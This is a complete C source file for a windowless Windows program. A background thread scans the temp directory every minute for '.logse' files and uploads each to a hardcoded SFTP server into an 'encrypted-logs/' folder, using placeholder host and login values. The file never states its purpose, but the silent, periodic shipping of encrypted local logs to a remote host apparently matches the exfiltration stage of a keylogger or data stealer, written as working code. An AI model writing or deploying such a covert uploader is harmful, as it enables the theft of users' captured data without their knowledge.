#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <shlobj.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <io.h>
#include <libssh2.h>
#include <libssh2_sftp.h>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "shell32.lib")

#define SFTP_HOST "mon-ip"
#define SFTP_PORT 2022
#define SFTP_USER "mon-user"
#define SFTP_PASS "mon-pass"
#define SFTP_REMOTE_DIR "encrypted-logs/"
#define SLEEP_SECONDS 60

volatile BOOL g_running = TRUE;
HANDLE g_worker = NULL;
char g_executablePath[MAX_PATH];

int upload_file(const char *local_file) {
    WSADATA wsadata;
    SOCKET sock = INVALID_SOCKET;
    struct sockaddr_in sin;
    LIBSSH2_SESSION *session = NULL;
    LIBSSH2_SFTP *sftp_session = NULL;
    LIBSSH2_SFTP_HANDLE *sftp_handle = NULL;
    FILE *local = NULL;
    int rc = 1;
    char buffer[16384];
    char remote_path[1024];
    const char *filename;

    if (WSAStartup(MAKEWORD(2, 0), &wsadata) != 0) goto cleanup;

    filename = strrchr(local_file, '\\');
    if (!filename) filename = strrchr(local_file, '/');
    filename = (filename) ? filename + 1 : local_file;

    snprintf(remote_path, sizeof(remote_path), "%s%s", SFTP_REMOTE_DIR, filename);

    local = fopen(local_file, "rb");
    if (!local) goto cleanup;

    sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock == INVALID_SOCKET) goto cleanup;

    sin.sin_family = AF_INET;
    sin.sin_port = htons(SFTP_PORT);
    sin.sin_addr.s_addr = inet_addr(SFTP_HOST);

    if (sin.sin_addr.s_addr == INADDR_NONE) {
        struct hostent *he = gethostbyname(SFTP_HOST);
        if (!he) goto cleanup;
        memcpy(&sin.sin_addr, he->h_addr, he->h_length);
    }

    if (connect(sock, (struct sockaddr*)&sin, sizeof(sin)) != 0) goto cleanup;

    if (libssh2_init(0) != 0) goto cleanup;

    session = libssh2_session_init();
    if (!session) goto cleanup;

    if (libssh2_session_handshake(session, (int)sock) != 0) goto cleanup;

    if (libssh2_userauth_password(session, SFTP_USER, SFTP_PASS) != 0) goto cleanup;

    sftp_session = libssh2_sftp_init(session);
    if (!sftp_session) goto cleanup;

    sftp_handle = libssh2_sftp_open(sftp_session, remote_path,
                                    LIBSSH2_FXF_WRITE | LIBSSH2_FXF_CREAT | LIBSSH2_FXF_TRUNC,
                                    LIBSSH2_SFTP_S_IRUSR | LIBSSH2_SFTP_S_IWUSR |
                                    LIBSSH2_SFTP_S_IRGRP | LIBSSH2_SFTP_S_IROTH);
    if (!sftp_handle) goto cleanup;

    size_t nread;
    while ((nread = fread(buffer, 1, sizeof(buffer), local)) > 0) {
        char *ptr = buffer;
        while (nread > 0) {
            ssize_t written = libssh2_sftp_write(sftp_handle, ptr, (size_t)nread);
            if (written < 0) goto cleanup;
            ptr += written;
            nread -= written;
        }
    }

    rc = 0;

cleanup:
    if (sftp_handle) libssh2_sftp_close(sftp_handle);
    if (sftp_session) libssh2_sftp_shutdown(sftp_session);
    if (session) {
        libssh2_session_disconnect(session, "Normal Shutdown");
        libssh2_session_free(session);
    }
    if (sock != INVALID_SOCKET) closesocket(sock);
    if (local) fclose(local);
    libssh2_exit();
    WSACleanup();

    return rc;
}

void get_temp_path_utf8(char *out, size_t outlen) {
    char tempPath[MAX_PATH];
    if (GetTempPathA(MAX_PATH, tempPath) > 0) {
        strncpy(out, tempPath, outlen);
        out[outlen - 1] = '\0';
    } else {
        strcpy(out, ".\\");
    }
}

void process_log_files_once() {
    char tempDir[MAX_PATH];
    get_temp_path_utf8(tempDir, sizeof(tempDir));

    char folderSearch[MAX_PATH];
    snprintf(folderSearch, sizeof(folderSearch), "%s*.logse", tempDir);

    struct _finddata_t fd;
    intptr_t h = _findfirst(folderSearch, &fd);
    if (h == -1) return;

    do {
        char filepath[MAX_PATH];
        snprintf(filepath, sizeof(filepath), "%s%s", tempDir, fd.name);
        upload_file(filepath);
    } while (_findnext(h, &fd) == 0);

    _findclose(h);
}

DWORD WINAPI worker_thread(LPVOID lp) {
    (void)lp;
    while (g_running) {
        process_log_files_once();
        for (int i = 0; i < SLEEP_SECONDS && g_running; ++i) Sleep(1000);
    }
    return 0;
}

int APIENTRY WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    (void)hInstance; (void)hPrevInstance; (void)lpCmdLine; (void)nCmdShow;

    if (GetModuleFileNameA(NULL, g_executablePath, MAX_PATH) == 0) {
        strcpy(g_executablePath, "uploader.exe");
    }

    g_running = TRUE;
    g_worker = CreateThread(NULL, 0, worker_thread, NULL, 0, NULL);

    MSG msg;
    while (GetMessage(&msg, NULL, 0, 0)) {
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }

    if (g_worker) {
        CloseHandle(g_worker);
        g_worker = NULL;
    }

    return 0;
}
